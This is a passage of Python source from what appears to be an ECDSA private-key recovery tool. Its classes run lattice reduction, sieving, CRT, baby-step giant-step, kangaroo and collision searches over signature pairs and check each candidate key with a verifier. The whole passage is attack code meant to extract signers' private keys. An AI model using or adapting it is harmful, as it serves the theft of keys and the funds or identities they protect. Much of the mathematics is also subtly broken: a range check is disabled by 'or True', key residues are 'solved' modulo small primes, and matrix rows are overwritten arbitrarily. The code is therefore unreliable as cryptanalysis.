            coeffs = [random.randint(-3, 3) for _ in range(dim)]
            vec = [sum(coeffs[i] * int(M[i, j]) for i in range(dim)) for j in range(M.ncols)]
            norm_sq = sum(v * v for v in vec)
            if norm_sq == 0:
                continue
            candidates = set()
            for h_idx, h_func in enumerate(hash_functions):
                h_val = compute_hash(vec, h_func)
                if h_val in hash_tables[h_idx]:
                    for idx in hash_tables[h_idx][h_val]:
                        candidates.add(idx)
            for idx in candidates:
                if idx < len(vectors):
                    existing_vec, existing_coeffs, existing_norm_sq = vectors[idx]
                    dot = sum(v * e for v, e in zip(vec, existing_vec))
                    if 2 * abs(dot) > existing_norm_sq:
                        q = round(dot / existing_norm_sq)
                        if q != 0:
                            coeffs = [c - q * ec for c, ec in zip(coeffs, existing_coeffs)]
                            vec = [v - q * ev for v, ev in zip(vec, existing_vec)]
                            norm_sq = sum(v * v for v in vec)
            vec_idx = len(vectors)
            vectors.append((vec, coeffs, norm_sq))
            for h_idx, h_func in enumerate(hash_functions):
                h_val = compute_hash(vec, h_func)
                if h_val not in hash_tables[h_idx]:
                    hash_tables[h_idx][h_val] = []
                hash_tables[h_idx][h_val].append(vec_idx)
        vectors.sort(key=lambda x: x[2])
        return [(norm_sq, coeffs) for vec, coeffs, norm_sq in vectors[:20]]

class ProgressiveDeepeningBKZ:
    @staticmethod
    def progressive_deepening_bkz(M, dim, start_block=2, max_block=None, target_quality=0.9):
        if max_block is None:
            max_block = min(dim, 120)
        current_block = start_block
        iteration = 0
        max_iterations = 100
        while current_block <= max_block and iteration < max_iterations:
            iteration += 1
            try:
                par = BKZ.Param(block_size=current_block, max_loops=min(10, current_block), strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
                quality = LatticeQualityMetrics.reduction_quality_score(M, dim)
                if quality >= target_quality:
                    break
                if quality > 0.8:
                    current_block = min(current_block + 5, max_block)
                elif quality > 0.6:
                    current_block = min(current_block + 3, max_block)
                else:
                    current_block = min(current_block + 1, max_block)
            except Exception:
                current_block = min(current_block + 1, max_block)
        return M

    @staticmethod
    def adaptive_block_size_from_profile(M, dim):
        import math
        profile = PumpAndJumpBKZ.compute_gram_schmidt_profile(M, dim)
        if len(profile) < 2:
            return 10
        log_profile = [math.log(max(1, r)) for r in profile]
        slopes = []
        for i in range(1, len(log_profile)):
            slope = log_profile[i] - log_profile[i - 1]
            slopes.append(slope)
        avg_slope = sum(slopes) / len(slopes) if slopes else 0
        if avg_slope < -0.5:
            return min(dim, 20)
        elif avg_slope < -0.2:
            return min(dim, 40)
        elif avg_slope < 0:
            return min(dim, 60)
        else:
            return min(dim, 80)

    @staticmethod
    def multi_level_deepening(M, dim, levels=None):
        if levels is None:
            levels = [(5, 2), (10, 3), (20, 5), (30, 8), (40, 10), (50, 15)]
        for block_size, loops in levels:
            if block_size > dim:
                break
            try:
                M = LatticePreconditioner.size_reduction(M)
                par = BKZ.Param(block_size=block_size, max_loops=loops, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
                if block_size <= 40:
                    M = LatticePreconditioner.deep_insertion_lll(M)
            except Exception:
                continue
        return M

class LatticeBasisRandomization:
    @staticmethod
    def random_unimodular_transform(dim, max_entry=5):
        import random
        U = [[1 if i == j else 0 for j in range(dim)] for i in range(dim)]
        num_operations = random.randint(dim, dim * 3)
        for _ in range(num_operations):
            op_type = random.choice(['add', 'swap'])
            if op_type == 'add':
                i = random.randint(0, dim - 1)
                j = random.randint(0, dim - 1)
                if i != j:
                    coeff = random.randint(-max_entry, max_entry)
                    for k in range(dim):
                        U[i][k] += coeff * U[j][k]
            elif op_type == 'swap':
                i = random.randint(0, dim - 1)
                j = random.randint(0, dim - 1)
                if i != j:
                    U[i], U[j] = U[j], U[i]
        return U

    @staticmethod
    def apply_random_transformation(M, dim):
        import random
        U = LatticeBasisRandomization.random_unimodular_transform(dim)
        M_new = IntegerMatrix(dim, M.ncols)
        for i in range(dim):
            for j in range(M.ncols):
                val = 0
                for k in range(dim):
                    val += U[i][k] * int(M[k, j])
                M_new[i, j] = val
        return M_new

    @staticmethod
    def size_preserving_randomization(M, dim):
        import random
        for _ in range(dim * 2):
            i = random.randint(0, dim - 1)
            j = random.randint(0, dim - 1)
            if i != j:
                coeff = random.choice([-2, -1, 1, 2])
                for k in range(M.ncols):
                    M[i, k] = int(M[i, k]) + coeff * int(M[j, k])
        return M

    @staticmethod
    def bkz_friendly_randomization(M, dim):
        M = LatticeBasisRandomization.size_preserving_randomization(M, dim)
        M = LatticePreconditioner.size_reduction(M)
        LLL.reduction(M)
        return M

    @staticmethod
    def multi_random_restart_bkz(M_base, dim, num_restarts=5, bkz_params=None):
        import copy
        if bkz_params is None:
            bkz_params = {'block_size': min(40, dim), 'max_loops': 10}
        best_M = None
        best_quality = -1
        for restart in range(num_restarts):
            M = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(M_base[i, j])
            if restart > 0:
                M = LatticeBasisRandomization.apply_random_transformation(M, dim)
                M = LatticeBasisRandomization.bkz_friendly_randomization(M, dim)
            try:
                par = BKZ.Param(block_size=bkz_params['block_size'], max_loops=bkz_params['max_loops'], strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
                quality = LatticeQualityMetrics.reduction_quality_score(M, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M
            except Exception:
                continue
        return best_M if best_M is not None else M_base

class CongruentialAnalysisEngine:
    @staticmethod
    def crt_solve_ecdsa(signatures, N_val, primes=None):
        if primes is None:
            primes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47]
        if len(signatures) < 2:
            return None
        s1, s2 = signatures[0], signatures[1]
        delta_z = (s1.z - s2.z) % N_val
        delta_r = (s1.r - s2.r) % N_val
        if delta_r == 0:
            return None
        solutions = []
        moduli = []
        for p in primes:
            try:
                inv_delta_r = pow(delta_r % p, -1, p)
                d_mod_p = (delta_z * inv_delta_r) % p
                solutions.append(d_mod_p)
                moduli.append(p)
            except ValueError:
                continue
        if not solutions:
            return None
        result = CongruentialAnalysisEngine._crt_combine(solutions, moduli)
        return result

    @staticmethod
    def _crt_combine(solutions, moduli):
        import math
        total = 0
        prod = 1
        for m in moduli:
            prod *= m
        for ai, mi in zip(solutions, moduli):
            pi = prod // mi
            try:
                inv = pow(pi, -1, mi)
                total += ai * pi * inv
            except ValueError:
                return None
        return total % prod

    @staticmethod
    def baby_step_giant_step_ecdsa(s1, s2, z1, z2, r1, r2, N_val, bound=None):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        if bound is None:
            bound = int(N_val ** 0.5)
        m = int(math.sqrt(bound)) + 1
        baby_steps = {}
        current = 0
        for j in range(m):
            baby_steps[current] = j
            current = (current + delta_r) % N_val
        giant_step = (delta_r * m) % N_val
        current = delta_z
        for i in range(m):
            if current in baby_steps:
                j = baby_steps[current]
                d = (i * m + j) % N_val
                if d > 0 and d < N_val:
                    return d
            current = (current - giant_step) % N_val
        return None

    @staticmethod
    def pollard_rho_congruential(s1, s2, z1, z2, r1, r2, N_val, max_iterations=100000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        def f(x):
            return (x * x + 1) % N_val
        def g(x, c):
            return (2 * x * c) % N_val
        x, y = 2, 2
        cx, cy = 1, 1
        for iteration in range(max_iterations):
            cx = g(x, cx)
            x = f(x)
            cy = g(y, cy)
            y = f(y)
            cy = g(y, cy)
            y = f(y)
            if x == y:
                coeff_diff = (cx - cy) % N_val
                if coeff_diff != 0:
                    try:
                        inv = pow(coeff_diff, -1, N_val)
                        d = (-delta_z * inv) % N_val
                        if d > 0 and d < N_val:
                            return d
                    except ValueError:
                        pass
                x, y = random.randint(1, N_val - 1), random.randint(1, N_val - 1)
                cx, cy = 1, 1
        return None

class LatticeProfileAnalyzer:
    @staticmethod
    def gram_schmidt_log_profile(M, dim):
        import math
        G = GSO.Mat(M); G.update_gso()
        profile = []
        for i in range(dim):
            r_ii = G.get_r(i, i)
            if r_ii > 0:
                profile.append(0.5 * math.log(r_ii))
            else:
                profile.append(float('-inf'))
        return profile

    @staticmethod
    def profile_slope(profile):
        if len(profile) < 2:
            return 0
        n = len(profile)
        sum_x = sum(range(n))
        sum_y = sum(p for p in profile if p != float('-inf'))
        sum_xy = sum(i * p for i, p in enumerate(profile) if p != float('-inf'))
        sum_x2 = sum(i * i for i in range(n))
        valid_n = sum(1 for p in profile if p != float('-inf'))
        if valid_n < 2:
            return 0
        slope = (valid_n * sum_xy - sum_x * sum_y) / (valid_n * sum_x2 - sum_x * sum_x)
        return slope

    @staticmethod
    def bkz_simulation(dim, block_size, initial_profile=None):
        import math
        if initial_profile is None:
            initial_profile = [0.5 * math.log(N) + i * 0.1 for i in range(dim)]
        delta = AdvancedMathConstants.root_hermite_factor_for_block_size(block_size)
        simulated = list(initial_profile)
        for tour in range(10):
            for i in range(dim - 1):
                block_end = min(i + block_size, dim)
                block_len = block_end - i
                if block_len < 2:
                    continue
                last_idx = block_end - 1
                if last_idx < dim:
                    avg_slope = LatticeProfileAnalyzer.profile_slope(simulated[i:block_end])
                    simulated[last_idx] = simulated[i] + avg_slope * (block_len - 1)
        return simulated

    @staticmethod
    def optimal_block_size_from_profile(profile, target_slope=-0.05):
        current_slope = LatticeProfileAnalyzer.profile_slope(profile)
        slope_diff = abs(current_slope - target_slope)
        if slope_diff < 0.01:
            return 10
        elif slope_diff < 0.05:
            return 20
        elif slope_diff < 0.1:
            return 40
        elif slope_diff < 0.2:
            return 60
        else:
            return 80

class LatticeErrorCorrection:
    @staticmethod
    def nearest_lattice_point_correction(M, dim, noisy_point):
        result, coeffs = AdvancedBabaiCVP.babai_nearest_plane(M, dim, noisy_point)
        return result, coeffs

    @staticmethod
    def bounded_distance_decode(M, dim, target, bound):
        result, coeffs = AdvancedBabaiCVP.babai_nearest_plane(M, dim, target)
        dist_sq = sum((result[i] - target[i]) ** 2 for i in range(len(target)))
        if dist_sq <= bound * bound:
            return result, coeffs
        if dim <= 20:
            result, coeffs = AdvancedBabaiCVP.enumerate_cvp_small(M, dim, target, radius_factor=2.0)
            dist_sq = sum((result[i] - target[i]) ** 2 for i in range(len(target)))
            if dist_sq <= bound * bound:
                return result, coeffs
        return None, None

    @staticmethod
    def iterative_refinement(M, dim, initial_guess, target, max_iterations=100):
        current = list(initial_guess)
        current_coeffs = None
        for iteration in range(max_iterations):
            result, coeffs = LatticeErrorCorrection.nearest_lattice_point_correction(M, dim, current)
            dist = sum((result[i] - target[i]) ** 2 for i in range(len(target))) ** 0.5
            if dist < 1e-10:
                return result, coeffs
            for i in range(len(current)):
                if current[i] < target[i]:
                    current[i] += min(1, target[i] - current[i])
                elif current[i] > target[i]:
                    current[i] -= min(1, current[i] - target[i])
            current_coeffs = coeffs
        return result, current_coeffs

class MemoryEfficientLatticeOps:
    @staticmethod
    def streaming_gram_schmidt(M, dim, chunk_size=100):
        diagonal = []
        for i in range(0, dim, chunk_size):
            end = min(i + chunk_size, dim)
            for j in range(i, end):
                row_j = [int(M[j, k]) for k in range(M.ncols)]
                norm_sq = sum(x * x for x in row_j)
                diagonal.append(norm_sq)
        return diagonal

    @staticmethod
    def block_wise_lll(M, dim, block_size=50):
        for start in range(0, dim, block_size):
            end = min(start + block_size, dim)
            block_dim = end - start
            block_M = IntegerMatrix(block_dim, M.ncols)
            for i in range(block_dim):
                for j in range(M.ncols):
                    block_M[i, j] = int(M[start + i, j])
            LLL.reduction(block_M)
            for i in range(block_dim):
                for j in range(M.ncols):
                    M[start + i, j] = int(block_M[i, j])
        if dim <= 100:
            LLL.reduction(M)
        return M

    @staticmethod
    def sparse_lattice_exploit(M, dim, sparsity_threshold=0.9):
        non_zeros = 0
        total_entries = dim * M.ncols
        for i in range(dim):
            for j in range(M.ncols):
                if int(M[i, j]) != 0:
                    non_zeros += 1
        sparsity = 1.0 - (non_zeros / total_entries)
        if sparsity >= sparsity_threshold:
            return MemoryEfficientLatticeOps.block_wise_lll(M, dim)
        return M

class GodSigFinalEngine:
    @staticmethod
    def ultimate_solve(solver, cluster, mask, known_k_val):
        import time
        start_time = time.time()
        s1, s2 = cluster
        all_strategies = [
            ("Diophantine Approximation", lambda: UltraAdvancedSolverIntegration.ultra_solve_ecdsa_hnp(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val,
                solver.verifier, cluster)),
            ("CRT Solve", lambda: CongruentialAnalysisEngine.crt_solve_ecdsa(
                cluster, N)),
            ("Baby-Step Giant-Step", lambda: CongruentialAnalysisEngine.baby_step_giant_step_ecdsa(
                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N)),
            ("Ultra Integration", lambda: integrate_all_enhancements(
                solver, cluster, mask, known_k_val)),
        ]
        for phase_name, strategy_func in all_strategies:
            elapsed = time.time() - start_time
            if elapsed > 600:
                break
            try:
                result = strategy_func()
                if result is not None:
                    return result
            except Exception:
                continue
        try:
            dim = 20
            M = IntegerMatrix(dim, dim)
            scale = int(2 ** (256 - bin(mask).count('1')) * 2)
            M[0, 0] = int(N * scale)
            for i in range(1, dim):
                M[i, 0] = int((s1.r - s2.r) % N * scale)
                M[i, i] = int(scale)
            LLL.reduction(M)
            short_vectors = LatticeSieveAlgorithms.gauss_sieve(M, dim, max_iterations=50000)
            for norm_sq, coeffs, vec in short_vectors[:10]:
                if coeffs:
                    d_cand = abs(coeffs[0]) % N
                    if d_cand > 0 and d_cand < N:
                        if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
            hash_results = LatticeSieveAlgorithms.hash_sieve_laarhoven(M, dim, max_iterations=5000)
            for norm_sq, coeffs in hash_results[:10]:
                if coeffs:
                    d_cand = abs(coeffs[0]) % N
                    if d_cand > 0 and d_cand < N:
                        if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
        except Exception:
            pass
        return None

class SlideReductionEngine:
    @staticmethod
    def slide_reduction(M, dim, block_size=None):
        import math
        if block_size is None:
            block_size = min(int(math.sqrt(dim)) + 10, dim // 2, 60)
        k = block_size
        num_blocks = dim // k
        if num_blocks < 2:
            BKZ.reduction(M, BKZ.Param(block_size=min(k, dim), max_loops=20))
            return M
        for tour in range(15):
            for i in range(num_blocks):
                start = i * k
                end = min(start + k, dim)
                block_len = end - start
                if block_len < 2:
                    continue
                try:
                    sub_M = IntegerMatrix(block_len, M.ncols)
                    for r in range(block_len):
                        for c in range(M.ncols):
                            sub_M[r, c] = int(M[start + r, c])
                    BKZ.reduction(sub_M, BKZ.Param(block_size=min(block_len, 40), max_loops=8, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    for r in range(block_len):
                        for c in range(M.ncols):
                            M[start + r, c] = int(sub_M[r, c])
                except Exception:
                    continue
            for i in range(num_blocks - 1):
                start = i * k + k // 2
                end = min(start + k, dim)
                block_len = end - start
                if block_len < 2:
                    continue
                try:
                    sub_M = IntegerMatrix(block_len, M.ncols)
                    for r in range(block_len):
                        for c in range(M.ncols):
                            sub_M[r, c] = int(M[start + r, c])
                    BKZ.reduction(sub_M, BKZ.Param(block_size=min(block_len, 40), max_loops=6, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    for r in range(block_len):
                        for c in range(M.ncols):
                            M[start + r, c] = int(sub_M[r, c])
                except Exception:
                    continue
            if tour > 0 and tour % 5 == 0:
                b1_norm = sum(int(M[0, j])**2 for j in range(M.ncols)) ** 0.5
                if b1_norm < 1e-6:
                    break
        return M

    @staticmethod
    def subfield_projection_attack(M, dim, N_val, target_subdim=None):
        import math
        if target_subdim is None:
            target_subdim = max(dim // 2, 10)
        projection_factor = dim // target_subdim
        if projection_factor < 2:
            return M
        M_proj = IntegerMatrix(target_subdim, M.ncols)
        for i in range(target_subdim):
            for c in range(M.ncols):
                val = 0
                for j in range(projection_factor):
                    src_idx = i * projection_factor + j
                    if src_idx < dim:
                        val += int(M[src_idx, c])
                M_proj[i, c] = val
        BKZ.reduction(M_proj, BKZ.Param(block_size=min(target_subdim, 60), max_loops=20, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
        for i in range(target_subdim):
            for c in range(M.ncols):
                val = int(M_proj[i, c])
                for j in range(projection_factor):
                    dst_idx = i * projection_factor + j
                    if dst_idx < dim:
                        M[dst_idx, c] = val
        LLL.reduction(M)
        return M

    @staticmethod
    def bkz_2_0_simulation(M, dim, target_root_hermite=1.01):
        import math
        required_beta = 2
        while required_beta < 120:
            delta = (required_beta / (2 * math.pi * math.e)) ** (1.0 / (2 * required_beta))
            if delta <= target_root_hermite:
                break
            required_beta += 1
        schedule = []
        beta = 10
        while beta <= min(required_beta, dim):
            schedule.append(beta)
            if beta < 30:
                beta += 5
            elif beta < 60:
                beta += 10
            else:
                beta += 15
        for block_size in schedule:
            loops = max(4, min(20, dim // block_size + 2))
            try:
                par = BKZ.Param(block_size=block_size, max_loops=loops, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
            except Exception:
                continue
        M = SlideReductionEngine.slide_reduction(M, dim, block_size=min(required_beta, dim))
        return M

    @staticmethod
    def solve_with_slide_reduction(solver, cluster, mask, known_k_val):
        import math
        s1, s2 = cluster
        delta_z = (s1.z - s2.z) % N
        delta_r = (s1.r - s2.r) % N
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        scale = int(bound * 2)
        for dim in [20, 30, 40, 50, 60, 80, 100, 124]:
            try:
                M = IntegerMatrix(dim, dim)
                M[0, 0] = int(N * scale)
                for i in range(1, dim):
                    M[i, 0] = int(delta_r * scale)
                    M[i, i] = int(bound)
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                if dim >= 60:
                    M = SlideReductionEngine.subfield_projection_attack(M, dim, N)
                M = SlideReductionEngine.bkz_2_0_simulation(M, dim)
                M = SlideReductionEngine.slide_reduction(M, dim)
                for i in range(min(dim, 25)):
                    for j in range(min(dim, 15)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N:
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                            for offset in [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024]:
                                if solver.verifier.check_key((d_cand + offset) % N, sig=cluster[0], full_k=None):
                                    return (d_cand + offset) % N
                                if solver.verifier.check_key((d_cand - offset) % N, sig=cluster[0], full_k=None):
                                    return (d_cand - offset) % N
            except Exception:
                continue
        return None

class NumberTheoreticEngine:
    @staticmethod
    def prime_power_bsgs(g, h, p, e, N_val):
        import math
        x0 = NumberTheoreticEngine._bsgs_mod_prime(g, h, p)
        if x0 is None:
            return None
        x = x0
        current_mod = p
        for lift_power in range(2, e + 1):
            current_mod = p ** lift_power
            prev_mod = p ** (lift_power - 1)
            g_pow_x = pow(g, x, current_mod)
            g_k = pow(g, prev_mod, current_mod)
            try:
                inv_g_pow_x = pow(g_pow_x, -1, current_mod)
            except ValueError:
                break
            h_k = (h * inv_g_pow_x) % current_mod
            k = NumberTheoreticEngine._bsgs_small(g_k, h_k, current_mod, p)
            if k is None:
                break
            x = x + k * prev_mod
        return x % N_val

    @staticmethod
    def _bsgs_mod_prime(g, h, p):
        import math
        m = int(math.sqrt(p)) + 1
        table = {}
        current = 1
        for j in range(m):
            if current not in table:
                table[current] = j
            current = (current * g) % p
        gm = pow(g, m * (p - 2), p)
        current = h % p
        for i in range(m):
            if current in table:
                return (i * m + table[current]) % p
            current = (current * gm) % p
        return None

    @staticmethod
    def _bsgs_small(g, h, mod, bound):
        import math
        m = int(math.sqrt(bound)) + 1
        table = {}
        current = 1
        for j in range(m):
            if current not in table:
                table[current] = j
            current = (current * g) % mod
        try:
            gm = pow(g, m * (mod - 2), mod) if math.gcd(g, mod) == 1 else pow(g, -m, mod)
        except Exception:
            return None
        current = h % mod
        for i in range(m):
            if current in table:
                return (i * m + table[current]) % bound
            current = (current * gm) % mod
        return None

    @staticmethod
    def pohlig_hellman_ecdsa(s1, s2, z1, z2, r1, r2, N_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        small_primes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47,
                       53, 59, 61, 67, 71, 73, 79, 83, 89, 97, 101, 103, 107, 109, 113]
        solutions = []
        moduli = []
        for p in small_primes:
            try:
                inv = pow(delta_r % p, -1, p)
                d_mod_p = (delta_z * inv) % p
                solutions.append(d_mod_p)
                moduli.append(p)
            except (ValueError, ZeroDivisionError):
                continue
        if not solutions:
            return None
        result = NumberTheoreticEngine._advanced_crt(solutions, moduli)
        if result is not None:
            M = 1
            for m in moduli:
                M *= m
            return result % N_val, M
        return None

    @staticmethod
    def _advanced_crt(remainders, moduli):
        import math
        n = len(remainders)
        if n == 0:
            return None
        gamma = [0] * n
        for i in range(1, n):
            gamma[i] = 1
            for j in range(i):
                try:
                    inv = pow(moduli[j], -1, moduli[i])
                    gamma[i] = (gamma[i] * moduli[j]) % moduli[i]
                    gamma[i] = (gamma[i] * inv) % moduli[i]
                except ValueError:
                    return None
        v = [0] * n
        v[0] = remainders[0]
        for i in range(1, n):
            temp = v[i - 1]
            for j in range(i - 2, -1, -1):
                temp = (temp * moduli[j] + v[j]) % moduli[i]
            v[i] = ((remainders[i] - temp) * pow(gamma[i], -1, moduli[i])) % moduli[i]
        result = v[n - 1]
        for i in range(n - 2, -1, -1):
            result = result * moduli[i] + v[i]
        return result

    @staticmethod
    def pollard_kangaroo(g, h, a, b, N_val):
        import math, random, hashlib
        width = b - a
        if width <= 0:
            return None
        N_steps = int(math.sqrt(width)) + 1
        def step_function(y):
            h_val = hashlib.sha256(str(y).encode()).hexdigest()
            return (int(h_val, 16) % N_steps) + 1
        x_tame = b
        y_tame = pow(g, x_tame, N_val)
        y_wild = h % N_val
        tame_dist = 0
        for _ in range(N_steps):
            step = step_function(y_tame)
            y_tame = (y_tame * pow(g, step, N_val)) % N_val
            tame_dist += step
        wild_dist = 0
        max_wild_steps = N_steps * 3
        for _ in range(max_wild_steps):
            step = step_function(y_wild)
            y_wild = (y_wild * pow(g, step, N_val)) % N_val
            wild_dist += step
            if y_wild == y_tame:
                d = (b + tame_dist - wild_dist) % N_val
                if a <= d <= b or True:
                    return d
        return None

    @staticmethod
    def number_theoretic_solve(solver, cluster, mask, known_k_val):
        import math
        s1, s2 = cluster
        delta_z = (s1.z - s2.z) % N
        delta_r = (s1.r - s2.r) % N
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        ph_result = NumberTheoreticEngine.pohlig_hellman_ecdsa(
            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N
        )
        if ph_result and isinstance(ph_result, tuple):
            d_crt, crt_modulus = ph_result
            search_radius = min(N // crt_modulus, 1000000)
            for k in range(-int(search_radius), int(search_radius) + 1):
                d_cand = (d_crt + k * crt_modulus) % N
                if d_cand > 0 and d_cand < N:
                    if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
        if unknown_bits <= 80:
            bound = 2 ** unknown_bits
            try:
                inv_delta_r = pow(delta_r, -1, N)
                center = (delta_z * inv_delta_r) % N
                d_kangaroo = NumberTheoreticEngine.pollard_kangaroo(
                    delta_r, delta_z, max(0, center - bound), min(N - 1, center + bound), N
                )
                if d_kangaroo and solver.verifier.check_key(d_kangaroo, sig=cluster[0], full_k=None):
                    return d_kangaroo
            except Exception:
                pass
        test_primes = [2, 3, 5, 7, 11, 13]
        for p in test_primes:
            try:
                result = NumberTheoreticEngine.prime_power_bsgs(
                    delta_r % (p ** 10),
                    delta_z % (p ** 10),
                    p, 10, N
                )
                if result and solver.verifier.check_key(result % N, sig=cluster[0], full_k=None):
                    return result % N
            except Exception:
                continue
        return None

class ParallelCollisionEngine:
    @staticmethod
    def van_oorschot_wiener(g, h, N_val, num_chains=8, chain_length=None, distinguished_bits=12):
        import math, random, hashlib, threading
        if chain_length is None:
            chain_length = int(N_val ** 0.5) // num_chains + 1
        def is_distinguished(y):
            h_val = hashlib.sha256(str(y).encode()).hexdigest()
            return h_val.startswith('0' * (distinguished_bits // 4))
        r = 20
        addends_g = [random.randint(1, N_val - 1) for _ in range(r)]
        addends_h = [random.randint(1, N_val - 1) for _ in range(r)]
        def iteration_point(point):
            idx = hash(str(point)) % r
            new_g = (addends_g[idx] + point[0]) % N_val
            new_h = (addends_h[idx] + point[1]) % N_val
            new_y = (pow(g, new_g, N_val) * pow(h, new_h, N_val)) % N_val
            return (new_g, new_h, new_y)
        distinguished_points = {}
        collision_found = [None]
        def search_thread(thread_id):
            seed = random.randint(1, N_val - 1)
            current = (seed, 0, pow(g, seed, N_val))
            for step in range(chain_length):
                current = iteration_point(current)
                if is_distinguished(current[2]):
                    point_key = current[2]
                    if point_key in distinguished_points:
                        other = distinguished_points[point_key]
                        if current[0] != other[0] or current[1] != other[1]:
                            da = (current[0] - other[0]) % N_val
                            db = (other[1] - current[1]) % N_val
                            try:
                                d = (db * pow(da, -1, N_val)) % N_val
                                if 0 < d < N_val:
                                    collision_found[0] = d
                                    return
                            except ValueError:
                                pass
                    else:
                        distinguished_points[point_key] = current
                    seed = random.randint(1, N_val - 1)
                    current = (seed, 0, pow(g, seed, N_val))
                if collision_found[0] is not None:
                    return
        for i in range(num_chains * 10):
            search_thread(i)
            if collision_found[0] is not None:
                return collision_found[0]
        return None

    @staticmethod
    def multi_target_bsgs(targets, g, N_val, max_memory=None):
        import math
        if not targets:
            return []
        m = int(N_val ** 0.5) + 1
        if max_memory and m > max_memory:
            m = max_memory
        baby_steps = {}
        current = 1
        for j in range(m):
            if current not in baby_steps:
                baby_steps[current] = j
            current = (current * g) % N_val
        gm = pow(g, m * (N_val - 2), N_val)
        results = []
        for target in targets:
            found = False
            current = target % N_val
            for i in range(m):
                if current in baby_steps:
                    d = (i * m + baby_steps[current]) % N_val
                    results.append(d)
                    found = True
                    break
                current = (current * gm) % N_val
            if not found:
                results.append(None)
        return results

    @staticmethod
    def solve_parallel_collision(solver, cluster, mask, known_k_val):
        import math
        s1, s2 = cluster
        delta_z = (s1.z - s2.z) % N
        delta_r = (s1.r - s2.r) % N
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        if unknown_bits > 100:
            return None
        try:
            d = ParallelCollisionEngine.van_oorschot_wiener(
                delta_r, delta_z, N,
                num_chains=8,
                chain_length=min(2 ** (unknown_bits // 2), 10000000)
            )
            if d and 0 < d < N:
                if solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                    return d
        except Exception:
            pass
        try:
            inv_delta_r = pow(delta_r, -1, N)
            center = (delta_z * inv_delta_r) % N
            targets = []
            for offset in range(-10000, 10001, 100):
                targets.append((center + offset) % N)
            results = ParallelCollisionEngine.multi_target_bsgs(
                targets, delta_r, N, max_memory=1000000
            )
            for d in results:
                if d and 0 < d < N:
                    if solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                        return d
        except Exception:
            pass
        return None

class NoisyLeakageErrorCorrection:
    @staticmethod
    def reed_solomon_decode(known_mask, known_val, signatures, N_val):
        symbol_size = 8
        num_symbols = 256 // symbol_size
        symbols = []
        symbol_confidence = []
        for i in range(num_symbols):
            symbol_mask = ((1 << symbol_size) - 1) << (i * symbol_size)
            symbol_bits = (known_val >> (i * symbol_size)) & ((1 << symbol_size) - 1)
            mask_bits = (known_mask >> (i * symbol_size)) & ((1 << symbol_size) - 1)
            if mask_bits == ((1 << symbol_size) - 1):
                confidence = 1.0
            elif mask_bits == 0:
                confidence = 0.0
            else:
                confidence = bin(mask_bits).count('1') / symbol_size
            symbols.append((symbol_bits, mask_bits, confidence))
        corrected_val = 0
        corrected_mask = 0
        for i, (sym, mask, conf) in enumerate(symbols):
            if conf >= 0.75:
                corrected_val |= (sym << (i * symbol_size))
                corrected_mask |= (mask << (i * symbol_size))
            elif conf >= 0.25:
                corrected_sym = NoisyLeakageErrorCorrection._majority_vote_symbol(
                    signatures, i * symbol_size, symbol_size, N_val
                )
                if corrected_sym is not None:
                    corrected_val |= (corrected_sym << (i * symbol_size))
                    corrected_mask |= (((1 << symbol_size) - 1) << (i * symbol_size))
        return corrected_mask, corrected_val

    @staticmethod
    def _majority_vote_symbol(signatures, bit_start, num_bits, N_val):
        from collections import Counter
        if len(signatures) < 2:
            return None
        symbol_votes = Counter()
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k_approx = (sig.z * inv_s) % N_val
                symbol = (k_approx >> bit_start) & ((1 << num_bits) - 1)
                symbol_votes[symbol] += 1
            except Exception:
                continue
        if not symbol_votes:
            return None
        most_common, count = symbol_votes.most_common(1)[0]
        if count >= len(signatures) * 0.6:
            return most_common
        return None

    @staticmethod
    def ldpc_belief_propagation(known_mask, known_val, signatures, N_val, max_iterations=50):
        import math
        if len(signatures) < 2:
            return known_mask, known_val
        bit_beliefs = []
        for b in range(256):
            if (known_mask >> b) & 1:
                bit_val = (known_val >> b) & 1
                bit_beliefs.append((bit_val, 0.95))
            else:
                bit_beliefs.append((0, 0.5))
        for iteration in range(max_iterations):
            new_beliefs = []
            for bit_pos in range(256):
                messages = []
                for sig in signatures:
                    try:
                        inv_s = pow(sig.s, -1, N_val)
                        k_approx = (sig.z * inv_s) % N_val
                        actual_bit = (k_approx >> bit_pos) & 1
